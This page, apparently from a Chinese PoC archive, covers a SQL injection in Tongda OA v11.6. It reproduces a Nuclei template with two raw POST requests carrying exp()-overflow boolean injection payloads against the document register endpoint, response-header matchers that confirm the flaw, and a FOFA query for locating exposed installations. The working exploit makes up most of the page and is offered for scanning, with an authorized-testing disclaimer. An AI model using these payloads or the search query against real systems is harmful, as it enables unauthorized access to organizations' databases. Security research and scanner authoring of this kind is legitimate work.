---
title: 'tongda-insert-sqli: Tongda OA v11.6 Insert Parameter - SQL Injection'
cve: ''
severity: 高危
type: ''
vendor: tongda2000
product: Tongda OA
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/tongda/tongda-insert-sqli.yaml
biupoc_url: https://poc.biu.life/ti/M9-kpDwbpZeMNq7YnhQAUjqTFl05KHbtL1_ppY1pi0Qzxl7QfcV8TOSpBEzZH1375_pNZWE8aqDGTgMCLtbtFE8EVhhe5G5z16wqyw14P7rnOi_O
references:
- https://s4e.io/tools/tongda-oa-insert-parameter-sql-injection
- https://www.greynoise.io/resources/noiseletter-february-2026
- https://vuldb.com/?id.282899
- https://update.nsfocusglobal.com/update/listNewipsDetail/v/rule5.6.11_v2
- https://github.com/Yu1e/vuls/blob/main/SQL%20injection%20vulnerability%20exists%20in%20Tongda%20OA.md
- https://www.sentinelone.com/vulnerability-database/cve-2024-10600/
- https://viz.greynoise.io/tags/tongda-oa-v11-6-insert-parameter-sql-injection-attempt
---

# tongda-insert-sqli: Tongda OA v11.6 Insert Parameter - SQL Injection

> 数据来源：[BiuPoC](https://poc.biu.life/ti/M9-kpDwbpZeMNq7YnhQAUjqTFl05KHbtL1_ppY1pi0Qzxl7QfcV8TOSpBEzZH1375_pNZWE8aqDGTgMCLtbtFE8EVhhe5G5z16wqyw14P7rnOi_O) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：Tongda OA
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

Tongda OA v11.6 insert parameters contain SQL injection vulnerabilities, through which attackers can obtain sensitive database information

## PoC

```yaml
id: tongda-insert-sqli

info:
  name: Tongda OA v11.6 Insert Parameter - SQL Injection
  author: SleepingBag945
  severity: high
  description: |
    Tongda OA v11.6 insert parameters contain SQL injection vulnerabilities, through which attackers can obtain sensitive database information
  reference:
    - https://github.com/PeiQi0/PeiQi-WIKI-Book/blob/main/docs/wiki/oa/%E9%80%9A%E8%BE%BEOA/%E9%80%9A%E8%BE%BEOA%20v11.6%20insert%20SQL%E6%B3%A8%E5%85%A5%E6%BC%8F%E6%B4%9E.md
  classification:
    cpe: cpe:2.3:a:tongda2000:office_anywhere:*:*:*:*:*:*:*:*
    cwe-id: CWE-89
  metadata:
    verified: true
    max-request: 2
    vendor: tongda2000
    product: office_anywhere
    fofa-query: app="TDXK-通达OA"
  tags: tongda,sqli,intrusive,vuln

http:
  - raw:
      - |
        POST /general/document/index.php/recv/register/insert HTTP/1.1
        Host: {{Hostname}}
        Content-Type: application/x-www-form-urlencoded

        title)values("'"^exp(if(ascii(substr(MOD(5,2),1,1))<128,1,710)))# =1&_SERVER=
      - |
        POST /general/document/index.php/recv/register/insert HTTP/1.1
        Host: {{Hostname}}
        Content-Type: application/x-www-form-urlencoded

        title)values("'"^exp(if(ascii(substr(MOD(5,2),1,1))>128,1,710)))# =1&_SERVER=

    matchers-condition: and
    matchers:
      - type: word
        part: header_1
        words:
          - "PHPSESSID="
          - "register_for/?rid="
        condition: and

      - type: word
        part: header_2
        words:
          - "register_for/?rid="
        negative: true
# digest: 4b0a00483046022100a20f36821d8cc53b7911a4a3509f1c11fe2cb7b73426b83e8edb0f13322f946b02210085bc751a47cfbc97fc4b986b7c77c7a0de0daa00199c805b8768f272ec8c3c45:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_tongda-insert-sqli-tongda-oa-v11-6-insert-parameter-sql-injection.yaml`](../../pocs/2025/2025_tongda-insert-sqli-tongda-oa-v11-6-insert-parameter-sql-injection.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/tongda/tongda-insert-sqli.yaml
- https://s4e.io/tools/tongda-oa-insert-parameter-sql-injection
- https://www.greynoise.io/resources/noiseletter-february-2026
- https://vuldb.com/?id.282899
- https://update.nsfocusglobal.com/update/listNewipsDetail/v/rule5.6.11_v2
- https://github.com/Yu1e/vuls/blob/main/SQL%20injection%20vulnerability%20exists%20in%20Tongda%20OA.md
- https://www.sentinelone.com/vulnerability-database/cve-2024-10600/
- https://viz.greynoise.io/tags/tongda-oa-v11-6-insert-parameter-sql-injection-attempt
